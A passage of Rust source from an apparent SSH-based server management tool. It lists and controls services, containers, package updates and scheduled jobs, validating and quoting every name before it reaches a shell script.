//! Server operations pages: 서비스 (systemd, or OpenRC as on Alpine), 컨테이너 (Docker / Podman), 업데이트 (the package manager)
//! and 예약 작업 (cron, systemd timers, at).
//!
//! Listing is read-only and runs as the login user (the listing of updates and containers can also run
//! with administrator rights when the server needs it). Changing something (start / stop / restart a
//! service or container, apply updates) goes through `run_root`, like the other pages that change a
//! server. Every name that reaches a script is validated first and quoted; nothing the screen sends is
//! put into a command line unchecked. Output is understood here, in Rust, so it is tested with captured text.

use crate::conn::connect;
use crate::cwd::lf;
use crate::detail::{DetailReport, DetailSection};
use crate::disk::DiskFinding;
use crate::executor::run;
use crate::sshd::{admin_text, run_root, Admin, RootRun};
use crate::Timeouts;
use ess_core::model::{Hop, KeyEntry, Server};
use ess_core::{Error, Result};
use serde::Serialize;
use std::collections::HashMap;
use std::time::Duration;

/// A name safe to put inside single quotes in a shell script and to pass as an argument.
fn safe_name(n: &str, extra: &[char]) -> bool {
    !n.is_empty() && n.len() <= 256 && n.chars().next().is_some_and(|c| c.is_ascii_alphanumeric()) && n.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-') || extra.contains(&c))
}

fn marker(out: &str, name: &str) -> Option<String> {
    out.lines().find_map(|l| l.trim_end().strip_prefix(name).and_then(|r| r.strip_prefix('=')).map(|v| v.trim().to_string()))
}

/// The LAST `NAME=value` line. The script prints its own result lines after the program's output, so a
/// program (or a package script) that prints a look-alike line earlier cannot overrule the real one.
pub(crate) fn marker_last(out: &str, name: &str) -> Option<String> {
    out.lines().rev().find_map(|l| l.trim_end().strip_prefix(name).and_then(|r| r.strip_prefix('=')).map(|v| v.trim().to_string()))
}

/// Lines between a `ESS_X` marker line and the next `ESS_` marker line.
pub(crate) fn block<'a>(out: &'a str, name: &str) -> Vec<&'a str> {
    let mut it = out.lines().skip_while(|l| l.trim_end() != name);
    it.next();
    it.take_while(|l| !l.starts_with("ESS_")).collect()
}

/// Run a script as the login user (`admin` false) or as administrator.
pub(crate) enum Ran {
    Out(String),
    NoAdmin(Admin),
}

#[allow(clippy::too_many_arguments)]
pub(crate) async fn exec(server: &Server, key: &KeyEntry, via: &[Hop], sudo: Option<&str>, admin: bool, script: &str, timeout: Duration, timeouts: Timeouts) -> Result<Ran> {
    let h = connect(server, key, via, timeouts.connect, false).await?;
    let r: Result<Ran> = async {
        if admin {
            match run_root(&h, script, sudo, timeout).await? {
                RootRun::Output(o) => Ok(Ran::Out(o)),
                RootRun::NoAdmin(a) => Ok(Ran::NoAdmin(a)),
            }
        } else {
            Ok(Ran::Out(run(&h, "sh -s", lf(script).as_bytes(), timeout).await?.stdout))
        }
    }
    .await;
    let _ = h.disconnect(russh::Disconnect::ByApplication, "", "en").await;
    r
}

/// What a change did.
#[derive(Debug, Clone, Serialize)]
pub struct OpResult {
    pub ok: bool,
    /// Why administrator rights were not available (when `ok` is false for that reason).
    pub admin: Admin,
    /// The end of the program's own output.
    pub output: String,
    /// One plain sentence.
    pub detail: String,
    /// The server asks for a restart (updates).
    pub reboot_required: bool,
}

pub(crate) fn no_admin(a: Admin) -> OpResult {
    OpResult { ok: false, detail: admin_text(&a), admin: a, output: String::new(), reboot_required: false }
}

/// The end of a program's output, one line at most 1500 characters (hostile text can not blow up the screen).
pub(crate) fn tail(s: &str, n: usize) -> String {
    let v: Vec<&str> = s.lines().filter(|l| !l.starts_with("ESS_")).collect();
    v[v.len().saturating_sub(n)..].iter().map(|l| l.chars().take(1500).collect::<String>()).collect::<Vec<_>>().join("\n").trim().to_string()
}

// ---- services (systemd, OpenRC) ---------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct ServiceUnit {
    pub name: String,
    /// `active`, `inactive`, `failed`, `activating` …
    pub active: String,
    /// `running`, `exited`, `dead`, `failed` …
    pub sub: String,
    /// `enabled`, `disabled`, `static`, `masked` … (empty when unknown)
    pub enabled: String,
    pub description: String,
}

#[derive(Debug, Clone, Serialize, Default, PartialEq, Eq)]
pub struct ServicesReport {
    /// The server runs systemd.
    pub systemd: bool,
    /// `systemd`, `openrc`, or empty when neither is found.
    pub init: String,
    pub units: Vec<ServiceUnit>,
}

const SERVICES_SCRIPT: &str = r#"export LC_ALL=C LANGUAGE=C
san() { sed 's/^ESS_/ESS-/' | cut -c1-1500 | head -n 20000; }
PATH="$PATH:/usr/sbin:/sbin"
if ! command -v systemctl >/dev/null 2>&1 || [ ! -d /run/systemd/system ]; then
  if command -v rc-status >/dev/null 2>&1 && command -v rc-service >/dev/null 2>&1; then
    echo ESS_OPENRC
    echo ESS_UNITS
    rc-status --all 2>/dev/null | san
    echo ESS_FILES
    rc-update show --verbose 2>/dev/null | san
    echo ESS_ALL
    rc-service --list 2>/dev/null | san
    echo ESS_END
    exit 0
  fi
  echo ESS_NO_SYSTEMD; echo ESS_END; exit 0
fi
echo ESS_UNITS
systemctl list-units --type=service --all --no-legend --no-pager --plain 2>/dev/null | san
echo ESS_FILES
systemctl list-unit-files --type=service --no-legend --no-pager --plain 2>/dev/null | san
echo ESS_END
"#;

/// OpenRC (Alpine, Gentoo): `rc-status --all` gives `name   [ started ]` per service, `rc-update show --verbose`
/// gives `name | runlevels` (nothing after the bar: not started at boot), `rc-service --list` every installed one.
fn parse_openrc(out: &str) -> ServicesReport {
    let mut state: HashMap<String, (String, String)> = HashMap::new();
    for l in block(out, "ESS_UNITS") {
        let t = l.trim();
        let (Some(open), Some(close)) = (t.rfind('['), t.rfind(']')) else { continue };
        let name = t[..open].trim();
        if close < open || name.is_empty() || name.contains(char::is_whitespace) || name.ends_with(':') {
            continue;
        }
        let word = t[open + 1..close].trim().to_lowercase();
        let (active, sub) = match word.as_str() {
            "started" => ("active", "running"),
            "stopped" => ("inactive", "dead"),
            "crashed" => ("failed", "crashed"),
            "starting" => ("activating", "starting"),
            "stopping" => ("deactivating", "stopping"),
            "inactive" | "scheduled" | "hotplugged" | "wanted" => ("inactive", "dead"),
            _ => ("inactive", "unknown"),
        };
        state.entry(name.to_string()).or_insert_with(|| (active.to_string(), sub.to_string()));
    }
    let mut boot: HashMap<String, bool> = HashMap::new();
    for l in block(out, "ESS_FILES") {
        if let Some((n, rl)) = l.split_once('|') {
            let n = n.trim();
            if !n.is_empty() && !n.contains(char::is_whitespace) {
                boot.insert(n.to_string(), !rl.trim().is_empty());
            }
        }
    }
    let mut names: Vec<String> = state.keys().cloned().collect();
    for l in block(out, "ESS_ALL") {
        let n = l.trim();
        if !n.is_empty() && !n.contains(char::is_whitespace) && !state.contains_key(n) {
            names.push(n.to_string());
        }
    }
    names.sort();
    names.dedup();
    let units = names
        .into_iter()
        .map(|n| {
            let (active, sub) = state.get(&n).cloned().unwrap_or(("inactive".into(), "dead".into()));
            let enabled = match boot.get(&n) {
                Some(true) => "enabled",
                _ => "disabled",
            };
            ServiceUnit { name: n, active, sub, enabled: enabled.into(), description: String::new() }
        })
        .collect();
    ServicesReport { systemd: false, init: "openrc".into(), units }
}

pub(crate) fn parse_services(out: &str) -> ServicesReport {
    if out.lines().any(|l| l.trim() == "ESS_OPENRC") {
        return parse_openrc(out);
    }
    if out.lines().any(|l| l.trim() == "ESS_NO_SYSTEMD") {
        return ServicesReport::default();
    }
    let files: HashMap<&str, &str> = block(out, "ESS_FILES")
        .into_iter()
        .filter_map(|l| {
            let mut it = l.split_whitespace();
            Some((it.next()?, it.next()?))
        })
        .collect();
    let mut units = Vec::new();
    for l in block(out, "ESS_UNITS") {
        let l = l.trim_start_matches(|c: char| c == '●' || c == '*' || c == '○' || c == '×' || c.is_whitespace());
        let mut it = l.split_whitespace();
        let (Some(name), Some(load), Some(active), Some(sub)) = (it.next(), it.next(), it.next(), it.next()) else { continue };
        if !name.ends_with(".service") || (load == "not-found" && active != "failed") {
            continue;
        }
        units.push(ServiceUnit { name: name.to_string(), active: active.to_string(), sub: sub.to_string(), enabled: files.get(name).copied().unwrap_or("").to_string(), description: it.collect::<Vec<_>>().join(" ") });
    }
    units.sort_by(|a, b| a.name.cmp(&b.name));
    ServicesReport { systemd: true, init: "systemd".into(), units }
}

pub async fn services_list(server: &Server, key: &KeyEntry, via: &[Hop], timeouts: Timeouts) -> Result<ServicesReport> {
    match exec(server, key, via, None, false, SERVICES_SCRIPT, Duration::from_secs(40).max(timeouts.command), timeouts).await? {
        Ran::Out(o) => Ok(parse_services(&o)),
        Ran::NoAdmin(_) => unreachable!("not run as administrator"),
    }
}

fn service_name(n: &str) -> Result<()> {
    // systemd units end in `.service`; OpenRC services are plain names
    if (n.ends_with(".service") || !n.contains('.')) && safe_name(n, &['@', ':']) {
        Ok(())
    } else {
        Err(Error::Invalid("unusual service name".into()))
    }
}

/// `systemctl status` and the last journal lines of one service (read-only; the journal needs the
/// right group on some servers, which the text then says).
pub async fn service_status(server: &Server, key: &KeyEntry, via: &[Hop], name: &str, timeouts: Timeouts) -> Result<String> {
    service_name(name)?;
    let script = format!(
        "export LC_ALL=C LANGUAGE=C\nPATH=\"$PATH:/usr/sbin:/sbin\"\nif [ -d /run/systemd/system ] && command -v systemctl >/dev/null 2>&1; then\nsystemctl status --no-pager -l -n 0 -- '{n}' 2>&1 | head -40\necho ESS_LOG\n(journalctl -u '{n}' -n 60 --no-pager 2>&1 | tail -60)\nelse\nrc-service '{n}' status 2>&1 | head -40\necho ESS_LOG\n(tail -n 500 /var/log/messages 2>&1 | grep -F -- '{n}' | tail -60)\nfi\necho ESS_END\n",
        n = name
    );
    match exec(server, key, via, None, false, &script, Duration::from_secs(40).max(timeouts.command), timeouts).await? {
        Ran::Out(o) => {
            let (st, log) = o.split_once("ESS_LOG\n").unwrap_or((&o, ""));
            let log = log.split("ESS_END").next().unwrap_or("").trim();
            Ok(format!("{}\n\n── journal ──\n{}", st.trim(), if log.is_empty() { "(no entries)" } else { log }))
        }
        Ran::NoAdmin(_) => unreachable!(),
    }
}

pub const SERVICE_ACTIONS: [&str; 6] = ["start", "stop", "restart", "reload", "enable", "disable"];

/// Start / stop / restart / reload, enable / disable one service as administrator.
pub async fn service_action(server: &Server, key: &KeyEntry, via: &[Hop], sudo: Option<&str>, name: &str, action: &str, timeouts: Timeouts) -> Result<OpResult> {
    service_name(name)?;
    if !SERVICE_ACTIONS.contains(&action) {
        return Err(Error::Invalid("unknown service action".into()));
    }
    let rc_cmd = match action {
        "enable" => format!("rc-update add '{name}' default"),
        "disable" => format!("rc-update del '{name}' default"),
        a => format!("rc-service '{name}' {a}"),
    };
    let script = format!(
        "export LC_ALL=C LANGUAGE=C\nPATH=\"$PATH:/usr/sbin:/sbin\"\nif [ -d /run/systemd/system ] && command -v systemctl >/dev/null 2>&1; then\nsystemctl {action} -- '{name}' 2>&1; RC=$?\nA=$(systemctl is-active -- '{name}' 2>&1 | head -1)\nE=$(systemctl is-enabled -- '{name}' 2>&1 | head -1)\nelse\n{rc_cmd} 2>&1; RC=$?\nA=$(rc-service '{name}' status 2>&1 | head -1)\nE=\nfi\necho \"ESS_ACTION_RC=$RC\"\necho \"ESS_ACTIVE=$A\"\necho \"ESS_ENABLED=$E\"\necho ESS_DONE\n"
    );
    Ok(match exec(server, key, via, sudo, true, &script, Duration::from_secs(120).max(timeouts.command), timeouts).await? {
        Ran::NoAdmin(a) => no_admin(a),
        Ran::Out(o) => {
            let rc = marker_last(&o, "ESS_ACTION_RC").and_then(|v| v.parse::<i32>().ok()).unwrap_or(-1);
            let active = marker_last(&o, "ESS_ACTIVE").unwrap_or_default();
            let ok = rc == 0;
            let detail = if ok { format!("{name}: {action} 완료 (지금 상태: {active})") } else { format!("{name}: {action} 실패 (종료 코드 {rc}, 지금 상태: {active})") };
            OpResult { ok, admin: Admin::Sudo, output: tail(&o, 12), detail, reboot_required: false }
        }
    })
}

// ---- containers --------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct Container {
    pub id: String,
    pub name: String,
    pub image: String,
    /// `running`, `exited`, `paused`, `created` …
    pub state: String,
    /// "Up 3 days", "Exited (0) 2 hours ago"
    pub status: String,
    pub ports: String,
}

#[derive(Debug, Clone, Serialize, Default, PartialEq, Eq)]
pub struct ContainersReport {
    /// `docker` or `podman`; none when neither is installed.
    pub engine: Option<String>,
    /// The engine refused the login user (not in the docker group): run again as administrator.
    pub need_admin: bool,
    pub containers: Vec<Container>,
    /// The engine's own error text, when it gave one.
    pub error: Option<String>,
    pub admin: Option<Admin>,
}

const CONTAINERS_SCRIPT: &str = r#"export LC_ALL=C LANGUAGE=C
san() { sed 's/^ESS_/ESS-/' | cut -c1-1500 | head -n 20000; }
PATH="$PATH:/usr/sbin:/sbin:/usr/local/bin"
E=""
if command -v docker >/dev/null 2>&1; then E=docker; elif command -v podman >/dev/null 2>&1; then E=podman; fi
if [ -z "$E" ]; then echo ESS_NO_ENGINE; echo ESS_END; exit 0; fi
echo "ESS_ENGINE=$E"
out=$($E ps -a --format '{{.ID}}	{{.Names}}	{{.Image}}	{{.State}}	{{.Status}}	{{.Ports}}' 2>&1); rc=$?
if [ $rc -ne 0 ]; then echo ESS_ERR; echo "$out" | san | head -5; echo ESS_END; exit 0; fi
echo ESS_LIST
echo "$out" | san
echo ESS_END
"#;

pub(crate) fn parse_containers(out: &str) -> ContainersReport {
    if out.lines().any(|l| l.trim() == "ESS_NO_ENGINE") {
        return ContainersReport::default();
    }
    let engine = marker(out, "ESS_ENGINE");
    let err = block(out, "ESS_ERR").join("\n").trim().to_string();
    if !err.is_empty() {
        let need_admin = err.to_lowercase().contains("permission denied") || err.contains("Got permission denied");
        return ContainersReport { engine, need_admin, containers: vec![], error: Some(err), admin: None };
    }
    let containers = block(out, "ESS_LIST")
        .into_iter()
        .filter_map(|l| {
            let f: Vec<&str> = l.split('\t').collect();
            if f.len() < 5 || f[0].trim().is_empty() {
                return None;
            }
            Some(Container { id: f[0].trim().to_string(), name: f[1].trim().to_string(), image: f[2].trim().to_string(), state: f[3].trim().to_string(), status: f[4].trim().to_string(), ports: f.get(5).map(|x| x.trim().to_string()).unwrap_or_default() })
        })
        .collect();
    ContainersReport { engine, need_admin: false, containers, error: None, admin: None }
}

pub async fn containers_list(server: &Server, key: &KeyEntry, via: &[Hop], sudo: Option<&str>, as_admin: bool, timeouts: Timeouts) -> Result<ContainersReport> {
    Ok(match exec(server, key, via, sudo, as_admin, CONTAINERS_SCRIPT, Duration::from_secs(60).max(timeouts.command), timeouts).await? {
        Ran::Out(o) => {
            let mut r = parse_containers(&o);
            if as_admin {
                r.admin = Some(if server.user == "root" { Admin::Root } else { Admin::Sudo });
            }
            r
        }
        Ran::NoAdmin(a) => ContainersReport { engine: None, need_admin: true, containers: vec![], error: Some(admin_text(&a)), admin: Some(a) },
    })
}

fn engine_ok(e: &str) -> Result<()> {
    if e == "docker" || e == "podman" {
        Ok(())
    } else {
        Err(Error::Invalid("unknown container engine".into()))
    }
}

fn container_id(n: &str) -> Result<()> {
    if safe_name(n, &[]) && n.len() <= 128 {
        Ok(())
    } else {
        Err(Error::Invalid("unusual container name".into()))
    }
}

/// The last lines of a container's log (read-only).
#[allow(clippy::too_many_arguments)]
pub async fn container_logs(server: &Server, key: &KeyEntry, via: &[Hop], sudo: Option<&str>, as_admin: bool, engine: &str, id: &str, timeouts: Timeouts) -> Result<String> {
    engine_ok(engine)?;
    container_id(id)?;
    let script = format!("export LC_ALL=C LANGUAGE=C\nPATH=\"$PATH:/usr/local/bin\"\n{engine} logs --tail 300 '{id}' 2>&1 | tail -300\necho ESS_END\n");
    Ok(match exec(server, key, via, sudo, as_admin, &script, Duration::from_secs(40).max(timeouts.command), timeouts).await? {
        Ran::Out(o) => tail(&o, 300),
        Ran::NoAdmin(a) => admin_text(&a),
    })
}

pub const CONTAINER_ACTIONS: [&str; 4] = ["start", "stop", "restart", "pause"];

#[allow(clippy::too_many_arguments)]
pub async fn container_action(server: &Server, key: &KeyEntry, via: &[Hop], sudo: Option<&str>, as_admin: bool, engine: &str, id: &str, action: &str, timeouts: Timeouts) -> Result<OpResult> {
    engine_ok(engine)?;
    container_id(id)?;
    if !CONTAINER_ACTIONS.contains(&action) {
        return Err(Error::Invalid("unknown container action".into()));
    }
    let script = format!("export LC_ALL=C LANGUAGE=C\nPATH=\"$PATH:/usr/local/bin\"\n{engine} {action} '{id}' 2>&1\necho \"ESS_ACTION_RC=$?\"\necho ESS_DONE\n");
    Ok(match exec(server, key, via, sudo, as_admin, &script, Duration::from_secs(120).max(timeouts.command), timeouts).await? {
        Ran::NoAdmin(a) => no_admin(a),
        Ran::Out(o) => {
            let rc = marker_last(&o, "ESS_ACTION_RC").and_then(|v| v.parse::<i32>().ok()).unwrap_or(-1);
            let detail = if rc == 0 { format!("{id}: {action} 완료") } else { format!("{id}: {action} 실패 (종료 코드 {rc})") };
            OpResult { ok: rc == 0, admin: Admin::Sudo, output: tail(&o, 12), detail, reboot_required: false }
        }
    })
}

// ---- updates -----------------------------------------------------------------------------------------------

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct PkgUpdate {
    pub name: String,
    /// Installed version ("" when the manager does not say).
    pub from: String,
    pub to: String,
    /// From a security repository (known only for apt).
    pub security: bool,
    pub repo: String,
}

#[derive(Debug, Clone, Serialize, Default, PartialEq, Eq)]
pub struct UpdatesReport {
    /// `apt`, `dnf`, `yum`, `zypper`, `pacman` or `apk`; none when not found.
    pub pm: Option<String>,
    pub packages: Vec<PkgUpdate>,
    pub reboot_required: bool,
    /// What the list is based on and what it cannot say.
    pub note: Option<String>,
    pub admin: Option<Admin>,
    /// The package lists were refreshed from the repositories just now (administrator).
    pub refreshed: bool,
}

const UPDATES_SCRIPT: &str = r#"export LC_ALL=C LANGUAGE=C DEBIAN_FRONTEND=noninteractive
san() { sed 's/^ESS_/ESS-/' | cut -c1-1500 | head -n 20000; }
PATH="$PATH:/usr/sbin:/sbin:/usr/local/sbin:/usr/local/bin"
PM=""
for p in apt-get dnf yum zypper pacman apk; do if command -v $p >/dev/null 2>&1; then PM=$p; break; fi; done
if [ -z "$PM" ]; then echo ESS_NO_PM; echo ESS_END; exit 0; fi
echo "ESS_PM=$PM"
[ -f /var/run/reboot-required ] && echo ESS_REBOOT=1
if [ "$ESS_REFRESH" = 1 ]; then
  case $PM in
    apt-get) apt-get update -q >/dev/null 2>&1 && echo ESS_REFRESHED=1;;
    dnf) dnf -q makecache >/dev/null 2>&1 && echo ESS_REFRESHED=1;;
    yum) yum -q makecache >/dev/null 2>&1 && echo ESS_REFRESHED=1;;
    zypper) zypper -q --non-interactive refresh >/dev/null 2>&1 && echo ESS_REFRESHED=1;;
    pacman) if command -v checkupdates >/dev/null 2>&1; then checkupdates >/dev/null 2>&1; case $? in 0|2) echo ESS_REFRESHED=1;; esac; fi;; # checkupdates fetches its own copy of the lists; the system's are never synced alone
    apk) apk update >/dev/null 2>&1 && echo ESS_REFRESHED=1;;
  esac
fi
echo ESS_LIST
{
case $PM in
  apt-get) apt list --upgradable 2>/dev/null;;
  dnf) dnf -q check-update 2>/dev/null;;
  yum) yum -q check-update 2>/dev/null;;
  zypper) zypper -q --non-interactive list-updates 2>/dev/null;;
  pacman) if command -v checkupdates >/dev/null 2>&1; then checkupdates 2>/dev/null; else pacman -Qu 2>/dev/null; fi;;
  apk) apk list --upgradable 2>/dev/null;;
esac
} | san
echo ESS_END
"#;

/// What one pending update changes, as the distribution's package manager can tell it (read-only; fetching it
/// needs the server to reach the internet).
#[derive(Debug, Clone, Serialize, Default, PartialEq, Eq)]
pub struct ChangelogReport {
    /// The program ran and printed something.
    pub ok: bool,
    /// What the program printed (the newest entries; cut to a readable size).
    pub text: String,
}

/// Change history (apt, dnf, yum) or package description (zypper, pacman, apk) of ONE package.
/// `apt-get changelog` fetches the maintainer's changelog from the distribution's servers.
fn changelog_script(pm: &str, pkg: &str) -> String {
    let body = match pm {
        "apt" => "run apt-get changelog \"$P\"",
        "dnf" => "OUT=$(run dnf -q updateinfo info \"$P\" 2>&1); RC=$?; if [ -z \"$OUT\" ]; then OUT=$(run dnf -q changelog --upgrades \"$P\" 2>&1); RC=$?; fi; echo \"$OUT\"; (exit $RC)",
        "yum" => "run yum -q updateinfo info \"$P\"",
        "zypper" => "run zypper -q --non-interactive info \"$P\"",
        "pacman" => "run pacman -Si \"$P\"",
        // apk: the text is what matters; its exit status is not reliable for an upgradable package
        _ => "OUT=$(run apk info -a \"$P\" 2>&1); RC=$?; [ -n \"$OUT\" ] && RC=0; echo \"$OUT\"; (exit $RC)",
    };
    format!(
        "export LC_ALL=C LANGUAGE=C PAGER=cat DEBIAN_FRONTEND=noninteractive\nsan() {{ sed 's/^ESS_/ESS-/' | cut -c1-400 | head -n 150; }}\nrun() {{ if timeout 1 true >/dev/null 2>&1; then timeout 30 \"$@\" </dev/null; elif timeout -t 1 true >/dev/null 2>&1; then timeout -t 30 \"$@\" </dev/null; else \"$@\" </dev/null; fi; }}\nP='{pkg}'\nOUT=$({body} 2>&1); RC=$?\necho \"ESS_RC=$RC\"\necho ESS_TEXT\nprintf '%s\\n' \"$OUT\" | grep -vE '^(Get:[0-9]+ |Fetched [0-9])' | san\necho ESS_END\n"
    )
}

pub(crate) fn parse_changelog(out: &str) -> ChangelogReport {
    let rc = marker_last(out, "ESS_RC").and_then(|v| v.parse::<i32>().ok()).unwrap_or(-1);
    let text = block(out, "ESS_TEXT").join("\n").trim().to_string();
    ChangelogReport { ok: rc == 0 && !text.is_empty(), text }
}

pub async fn updates_changelog(server: &Server, key: &KeyEntry, via: &[Hop], pm: &str, package: &str, timeouts: Timeouts) -> Result<ChangelogReport> {
    if !["apt", "dnf", "yum", "zypper", "pacman", "apk"].contains(&pm) {
        return Err(Error::Invalid("unknown package manager".into()));
    }
    if !safe_name(package, &['+', ':']) {
        return Err(Error::Invalid("unusual package name".into()));
    }
    let script = changelog_script(pm, package);
    match exec(server, key, via, None, false, &script, Duration::from_secs(45).max(timeouts.command), timeouts).await? {
        Ran::Out(o) => Ok(parse_changelog(&o)),
        Ran::NoAdmin(_) => unreachable!("not run as administrator"),
    }
}

/// apk names carry their version: `openssl-3.1.4-r1` -> (`openssl`, `3.1.4-r1`).
fn split_apk(nv: &str) -> (String, String) {
    let parts: Vec<&str> = nv.rsplitn(3, '-').collect();
    if parts.len() == 3 && parts[0].starts_with('r') && parts[1].chars().next().is_some_and(|c| c.is_ascii_digit()) {
        (parts[2].to_string(), format!("{}-{}", parts[1], parts[0]))
    } else {
        (nv.to_string(), String::new())
    }
}

pub(crate) fn parse_updates(out: &str) -> UpdatesReport {
    if out.lines().any(|l| l.trim() == "ESS_NO_PM") {
        return UpdatesReport { note: Some("이 서버에서 패키지 관리자를 찾지 못했습니다.".into()), ..Default::default() };
    }
    let pm = marker(out, "ESS_PM").map(|p| p.replace("-get", ""));
    let mut packages = Vec::new();
    for l in block(out, "ESS_LIST") {
        let l = l.trim_end();
        if l.trim().is_empty() {
            if pm.as_deref() == Some("dnf") || pm.as_deref() == Some("yum") {
                // after the blank line dnf prints "Obsoleting Packages": not updates
                if !packages.is_empty() {
                    break;
                }
            }
            continue;
        }
        match pm.as_deref() {
            Some("apt") => {
                // name/suite[,suite] version arch [upgradable from: old]
                let Some((name, rest)) = l.split_once('/') else { continue };
                let mut it = rest.split_whitespace();
                let (Some(suites), Some(to)) = (it.next(), it.next()) else { continue };
                let from = l.split("upgradable from: ").nth(1).map(|x| x.trim_end_matches(']').trim().to_string()).unwrap_or_default();
                packages.push(PkgUpdate { name: name.to_string(), from, to: to.to_string(), security: suites.contains("security"), repo: suites.to_string() });
            }
            Some("dnf") | Some("yum") => {
                let f: Vec<&str> = l.split_whitespace().collect();
                if f.len() == 3 && f[0].contains('.') && !l.starts_with("Obsoleting") && !l.starts_with("Security:") {
                    let name = f[0].rsplit_once('.').map(|x| x.0).unwrap_or(f[0]);
                    packages.push(PkgUpdate { name: name.to_string(), from: String::new(), to: f[1].to_string(), security: false, repo: f[2].to_string() });
                }
            }
            Some("zypper") => {
                let f: Vec<&str> = l.split('|').map(str::trim).collect();
                if f.len() >= 6 && f[0] == "v" {
                    packages.push(PkgUpdate { name: f[2].to_string(), from: f[3].to_string(), to: f[4].to_string(), security: false, repo: f[1].to_string() });
                }
            }
            Some("pacman") => {
                // name old -> new
                let f: Vec<&str> = l.split_whitespace().collect();
                if f.len() >= 4 && f[2] == "->" {
                    packages.push(PkgUpdate { name: f[0].to_string(), from: f[1].to_string(), to: f[3].to_string(), security: false, repo: String::new() });
                }
            }
            Some("apk") => {
                // name-newver arch {origin} (license) [upgradable from: name-oldver]
                let first = l.split_whitespace().next().unwrap_or("");
                let (name, to) = split_apk(first);
                let from = l.split("upgradable from: ").nth(1).map(|x| split_apk(x.trim_end_matches(']').trim()).1).unwrap_or_default();
                if !name.is_empty() && !to.is_empty() {
                    packages.push(PkgUpdate { name, from, to, security: false, repo: String::new() });
                }
            }
            _ => {}
        }
    }
    packages.sort_by(|a, b| b.security.cmp(&a.security).then_with(|| a.name.cmp(&b.name)));
    packages.dedup_by(|a, b| a.name == b.name);
    let note = match pm.as_deref() {
        Some("apt") => Some("목록은 서버가 마지막으로 확인한 때의 것입니다. '새 업데이트 확인'을 누르면 지금 확인합니다.".to_string()),
        Some("pacman") => Some("Arch 는 일부만 올리면 시스템이 깨질 수 있어, 항상 전체를 한꺼번에 업데이트합니다.".to_string()),
        Some(_) => Some("보안 업데이트 구분은 apt(Debian·Ubuntu)에서만 표시합니다.".to_string()),
        None => None,
    };
    UpdatesReport { pm, packages, reboot_required: out.lines().any(|l| l.trim() == "ESS_REBOOT=1"), note, admin: None, refreshed: out.lines().any(|l| l.trim() == "ESS_REFRESHED=1") }
}

/// The updates the server has waiting. `refresh` first updates the package lists from the repositories
/// (administrator rights); without it the list is read as the login user from what the server knows.
pub async fn updates_list(server: &Server, key: &KeyEntry, via: &[Hop], sudo: Option<&str>, refresh: bool, timeouts: Timeouts) -> Result<UpdatesReport> {
    let script = format!("ESS_REFRESH={}\n{}", if refresh { 1 } else { 0 }, UPDATES_SCRIPT);
    Ok(match exec(server, key, via, sudo, refresh, &script, Duration::from_secs(300).max(timeouts.command), timeouts).await? {
        Ran::Out(o) => {
            let mut r = parse_updates(&o);
            if refresh {
                r.admin = Some(if server.user == "root" { Admin::Root } else { Admin::Sudo });
            }
            r
        }
        Ran::NoAdmin(a) => UpdatesReport { note: Some(admin_text(&a)), admin: Some(a), ..Default::default() },
    })
}

fn update_command(pm: &str, packages: &[String]) -> Result<String> {
    let pk = packages.join(" ");
    Ok(match pm {
        // never answer a question for the server (keep its own config files), never remove a package to make room
        "apt" => format!("apt-get -o DPkg::Lock::Timeout=120 install -y -q --only-upgrade --no-remove -o Dpkg::Options::=--force-confdef -o Dpkg::Options::=--force-confold {pk} </dev/null"),
        "dnf" => format!("dnf upgrade -y -q {pk}"),
        "yum" => format!("yum update -y -q {pk}"),
        "zypper" => format!("( zypper --non-interactive --auto-agree-with-licenses update {pk}; r=$?; case $r in 102|103) r=0;; esac; exit $r )"),
        // Arch must never be upgraded in part: the whole system is brought up together, whichever boxes were ticked
        "pacman" => "pacman -Syu --noconfirm </dev/null".to_string(),
        "apk" => format!("apk add -u {pk}"),
        _ => return Err(Error::Invalid("unknown package manager".into())),
    })
}

/// Install the new versions of exactly the named packages (administrator rights).
pub async fn updates_apply(server: &Server, key: &KeyEntry, via: &[Hop], sudo: Option<&str>, pm: &str, packages: &[String], timeouts: Timeouts) -> Result<OpResult> {
    if packages.is_empty() || packages.len() > 1500 || !packages.iter().all(|p| safe_name(p, &['+', ':'])) {
        return Err(Error::Invalid("unusual package name".into()));
    }
    let cmd = update_command(pm, packages)?;
    // HUP and PIPE are ignored (the setting is inherited by the package tools): if the connection drops half way the
    // upgrade finishes instead of being killed in the middle of dpkg / rpm, which leaves the server half configured
    let script = format!("export LC_ALL=C LANGUAGE=C DEBIAN_FRONTEND=noninteractive\ntrap '' HUP PIPE\nPATH=\"$PATH:/usr/sbin:/sbin:/usr/local/sbin\"\necho ESS_BEGIN\n{cmd} 2>&1\necho \"ESS_APPLY_RC=$?\"\n[ -f /var/run/reboot-required ] && echo ESS_REBOOT=1\necho ESS_DONE\n");
    Ok(match exec(server, key, via, sudo, true, &script, Duration::from_secs(1800), timeouts).await? {
        Ran::NoAdmin(a) => no_admin(a),
        Ran::Out(o) => {
            let rc = marker_last(&o, "ESS_APPLY_RC").and_then(|v| v.parse::<i32>().ok()).unwrap_or(-1);
            let reboot = o.lines().any(|l| l.trim() == "ESS_REBOOT=1");
            let detail = if rc == 0 { format!("{}개 패키지를 업데이트했습니다.{}", packages.len(), if reboot { " 서버를 다시 시작해야 적용되는 것이 있습니다." } else { "" }) } else { format!("업데이트하지 못했습니다 (종료 코드 {rc}). 아래 기록을 확인하세요.") };
            OpResult { ok: rc == 0, admin: Admin::Sudo, output: tail(&o, 40), detail, reboot_required: reboot }
        }
    })
}

// ---- scheduled jobs ----------------------------------------------------------------------------------------

const SCHEDULE_SCRIPT: &str = r#"export LC_ALL=C LANGUAGE=C
san() { sed 's/^ESS_/ESS-/' | cut -c1-1500 | head -n 20000; }
PATH="$PATH:/usr/sbin:/sbin"
echo "ESS_WHOAMI=$(id -un)"
echo ESS_MYCRON
crontab -l 2>/dev/null | san
echo ESS_SYSCRON
for f in /etc/crontab /etc/cron.d/*; do [ -f "$f" ] && sed -e "s|^|$f	|" "$f" 2>/dev/null; done | san
echo ESS_PERIODIC
for d in hourly daily weekly monthly; do
  if [ -d /etc/cron.$d ]; then echo "$d	$(ls /etc/cron.$d 2>/dev/null | grep -v '^\.' | tr '\n' ' ')"
